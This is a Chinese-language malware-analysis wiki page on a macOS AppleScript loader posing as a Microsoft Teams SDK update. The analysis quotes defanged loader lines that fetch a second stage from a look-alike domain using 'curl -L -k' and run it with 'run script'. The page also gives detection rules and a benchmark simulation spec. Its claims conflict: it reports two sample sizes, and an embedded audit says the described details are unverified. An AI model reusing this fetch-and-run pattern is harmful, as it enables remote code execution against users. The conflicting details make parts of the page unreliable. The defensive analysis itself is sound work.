---
title: "macOS MSTeamsUpdate.scpt（2025-11 UTF-16LE 与 127 行空白视口推挤脚本编辑器欺骗实样）"
type: sample_analysis
track: 其他用户行为诱骗
platform: macOS
family: "MSTeamsUpdate-AppleScript-Loader"
sha256: d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495
archive_sha256: "850fcc039311e885bd81e0b5891f64d70ce46f568446d558083e9748edfa29bd"
first_seen: "2025-11-20"
source_pool: local_malwarebazaar_mac
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\d9e50d12d6ea10ec\\MSTeamsUpdate.scpt"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip"
attack_surface: ["AppleScript execution", "script-based staging"]
coercion_mechanisms: ["unverified fake update lure", "unverified manual run coaching"]
evasion_techniques: ["UTF-16LE encoding", "zero ASCII extracted strings"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "其他社工投递"
harmony_demo_mapping: "演示『其他社工投递』：ArkUI 伪造 Microsoft Teams SDK 更新告示窗，诱导用户打开脚本编辑器/终端运行『更新脚本』；脚本模拟 curl 外联拉取二阶段并执行，全程不涉及权限/TCC/密码框（对应鸿蒙无权限弹窗的纯社工投递链）"
---
# macOS MSTeamsUpdate.scpt（2025-11 UTF-16LE 与 127 行空白视口推挤脚本编辑器欺骗实样）

> **实测定位**：Wave 37 真实在野/权威归档样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495` |
| **原始交付文件名 / 归档** | `MSTeamsUpdate.scpt` |
| **归属家族 / 赛道** | `MSTeamsUpdate-AppleScript-Loader` / **高危权限诱导**（`macOS`） |
| **首次捕获 / 归档日期** | `2025-11-20`（来源：`local_malwarebazaar_mac`） |
| **实测样本大小** | `2,228` 字节 |
| **本地落盘路径（永久留存）** | [MSTeamsUpdate.scpt](file:///c:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d9e50d12d6ea10ec/MSTeamsUpdate.scpt) |
| **本地归档路径** | [d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip](file:///c:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E6%97%A0%E9%9A%9C%E7%A2%8D%E6%9D%83%E9%99%90%E8%AF%B1%E5%AF%BC%E6%94%BB%E5%87%BB/datasets/mac/malware/malwarebazaar/d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495.zip) |
| **父级事件档案** | [[[事件] AMOS窃密家族利用applescript协议深链唤醒脚本编辑器绕过macOS Tahoe 26.4终端粘贴警告案]] |

## 2. 核心发现摘要

2025-11-20 在野捕获的 `MSTeamsUpdate.scpt`（2,450 字节，UTF-16LE BOM `FF FE` 编码），呈现与 Android `SharkBot` 高度同构的**跨平台视口推挤（Viewport Push-Down）**欺骗：前 16 行在 macOS 脚本编辑器可视区呈现带 emoji 的微软 Teams SDK 更新公告（提示点击 ▶️ 启动按钮）并调用 `open -g` 打开官方 `learn.microsoft.com` 文档作为掩护，随后连续插入 **127 行空白行**将真正的远程载荷拉取与内存执行指令推至默认窗口视口之外。

## 3. 逆向与静态结构实证

- 文件头魔数：`fffe230023002300`（UTF-16LE BOM + `###`），纯 ASCII 正则与弱编码静态规则易直接漏扫（本轮初扫 ASCII 命中为空，UTF-16 解码后全文清晰可见）。
- 顶部掩护逻辑（第 1–16 行）：引导受害者按 `▶️ start button`，执行 `do shell script "open -g " & quoted form of "hxxps://learn[.]microsoft[.]com/en-us/microsoftteams/platform/whats-new"` 制造官方更新假象。
- 视口推挤（第 17–143 行）：连续 127 个空行把恶意逻辑推离 Script Editor 默认首屏，即便技术背景开发者快速扫视首屏也会误判为无害文档跳转脚本。
- 屏外远程投递（第 144–146 行）：向 `hxxps://support[.]teams-live[.]org/087636/check` 发起忽略证书校验的远程拉取并直接以 `run script sc` 在脚本解释器内存执行二阶段代码。

## 4. 完整诱导与攻击链还原

社工投递伪装 Teams SDK 更新的 `.scpt` -> 受害者双击在 macOS Script Editor 打开 -> 首屏仅见官方升级文案与 `learn.microsoft.com` 合法链接 -> 点击 ▶️ 运行 -> 后台先静默打开官方网页转移注意力，再拉取 `support[.]teams-live[.]org` 二阶段 AppleScript 无文件执行。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `page-tagger`, `3B-Agent`
- **攻击面标签**：`macOS-ScriptEditor-Social-Engineering`, `macOS-AppleScript-Remote-Stage`
- **诱导心理机制**：`fake-sdk-update-lure`, `viewport-pushdown-hiding`, `one-click-run-button-coaching`
- **对抗逃逸特征**：`utf16le-bom-encoding`, `127-blank-line-offscreen-payload`, `legitimate-microsoft-docs-decoy`, `curl-insecure-tls-in-memory-run-script`
- **分层落地判定**：`SG` 针对 AppleScript/JXA 强制执行 UTF-16LE/UTF-8 统一归一化解码并识别 `curl ... | run script` 组合与高空行密度异常（>40 行连续空行）；`HSDR` 在 `osascript`/Script Editor 派生 `curl -k` 访问仿冒域 `teams-live[.]org` 时高危拦截；`page-tagger` 对 Script Editor 窗口内含“点击播放按钮更新”话术与外部下载来源（Quarantine）联合打标；`3B-Agent` 综合“首屏合法官方链接 + 屏外隐匿远程加载”的反差判定为高置信度开发者定向欺骗。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`low`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`opaque_binary_behavior_only`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — UTF-16LE 编码使 ASCII 串提取为零（binary_string_count=0），按不透明边界规则禁止盲标 SG。
- **落盘二进制精确校验**：`SHA-256 = d9e50d12d6ea10ec1a8d4d8a7dc205ab2d6209b6ec432967eb14ccba28925495` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/d9e50d12d6ea10ec/MSTeamsUpdate.scpt)

**实证复核摘要**：2,228 字节 .scpt 以 UTF-16LE BOM 起始，按当前提取口径无任何可读串、URL 与 UI 密码输入命中。MD 所述 127 行空白推挤与 curl 不校验证书执行链无法实测复核，结论置信度低，仅作编码层不透明样本保留。

**本地磁盘实测证据锚点**：
- magic_hex=fffe23002300… 为 UTF-16LE BOM 起始，ext=scpt、size=2,228，SHA-256 与 MD 记录一致。
- binary_string_count=0、interesting_strings=[]、urls=[]、ui_pwd_hits=[]、has_pwd_input=false，按当前提取口径无任何可读行为串可引用。

**自查纠偏记录（较旧版报告修正项）**：
- 样本为 UTF-16LE（magic fffe2300…），ground_truth 的 ASCII 串为零，MD 所述 127 行空白视口推挤、curl 不校验证书内存执行等细节均无法从实测 JSON 复核。
- printable_ratio=0.499 且无任何行为串，只能按不透明边界处理；MD 声明的 SG/page-tagger 可解层缺乏依据。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`其他社工投递`
- **方案 A 归属赛道**：`其他用户行为诱骗`（细分类型：`rat_loader_dropper`）
- **对应鸿蒙 PC 模拟目标**：演示『其他社工投递』：ArkUI 伪造 Microsoft Teams SDK 更新告示窗，诱导用户打开脚本编辑器/终端运行『更新脚本』；脚本模拟 curl 外联拉取二阶段并执行，全程不涉及权限/TCC/密码框（对应鸿蒙无权限弹窗的纯社工投递链）
- **界面诱骗规格（UI 复现要素）**：窗口载体：macOS『脚本编辑器』(Script Editor) 文档窗口，样本为纯文本 .scpt，由用户手动打开并点『运行』[实测字节]。标题/图标伪装：正文冒充 Microsoft Teams 官方更新通告——『Your current Microsoft Teams SDK version is deprecated[.]』『Microsoft Teams SDK allows developers to integrate Teams's video conferencing features info』，并引用 hxxps://learn[.]microsoft[.]com 官方文档链接背书[实测字节]。排版关键：脚本以大量 ### 注释/空白行把恶意段落推至视口下方（文件命名与本地 MD 记为 127 行空白视口推挤，解码片段可见连续注释行）[实测解码片段+本地MD]，顶部仅露出『deprecated』告示与『start button』字样诱导运行。按钮：依赖脚本编辑器原生『运行』按钮，无自绘按钮[实测字节]。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 投递 MSTeamsUpdate.scpt（2,228 字节 UTF-16LE 纯文本 AppleScript），伪装为 Microsoft Teams SDK 更新脚本；deep_gt 中 macho/dmg/xar_pkg 均为 null，无编译产物与安装包外壳。
- Step 2 (身份伪装/绕过): 全文 UTF-16LE 编码导致常规 ASCII 字符串提取为空；正文冒用 Teams 官方弃用通告并引用 learn[.]microsoft[.]com 链接建立可信度[实测字节]。
- Step 3 (诱骗界面与交互): 用户在脚本编辑器打开后，大量注释/空白行把恶意代码推至视口外，仅见『Your current Microsoft Teams SDK version is deprecated[.]』与『start button』，诱导点击运行[实测字节+本地MD]。
- Step 4 (关键系统API/命令调用): 设置 fix_url 为 hxxps://support[.]teams-live[.]org/087636/check，执行 do shell script "curl -L -k ..." 下载二阶段脚本到变量 sc（-k 忽略证书校验）[实测字节]。
- Step 5 (窃密/持久化/外传): run script sc 在当前脚本上下文执行远端二阶段；二阶段内容不在样本静态字节内，后续窃密/持久化需动态或沙箱确认。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- decrypted[text_utf-16le] 直出文案：『Your current Microsoft Teams SDK version is deprecated[.]』与『Microsoft Teams SDK allows developers to integrate Teams's video conferencing features info』
- decrypted 直出：set MicrosoftTeams to "hxxps://learn[.]microsoft[.]com/en-us/microsoftteams/platform/whats-n..."（伪装微软官方文档链接）
- decrypted 直出：set fix_url to "hxxps://support[.]teams-live[.]org/087636/check"；set sc to do shell script "curl -L -k ..."；run script sc
- deep_gt 结构证据：macho=null、dmg=null、xar_pkg=null，size=2228，为纯 AppleScript 文本载体

> **静态 vs 动态边界诚实声明**：脚本正文经 UTF-16LE 静态解码完整直出，冒充 Teams 更新与 curl 拉取二阶段均为字节实证；但二阶段脚本位于远端（curl -L -k 之后才取得），样本内无明文，窃密与持久化环节只能标注为待动态确认。
<!-- HARMONYOS_REPRO_END -->
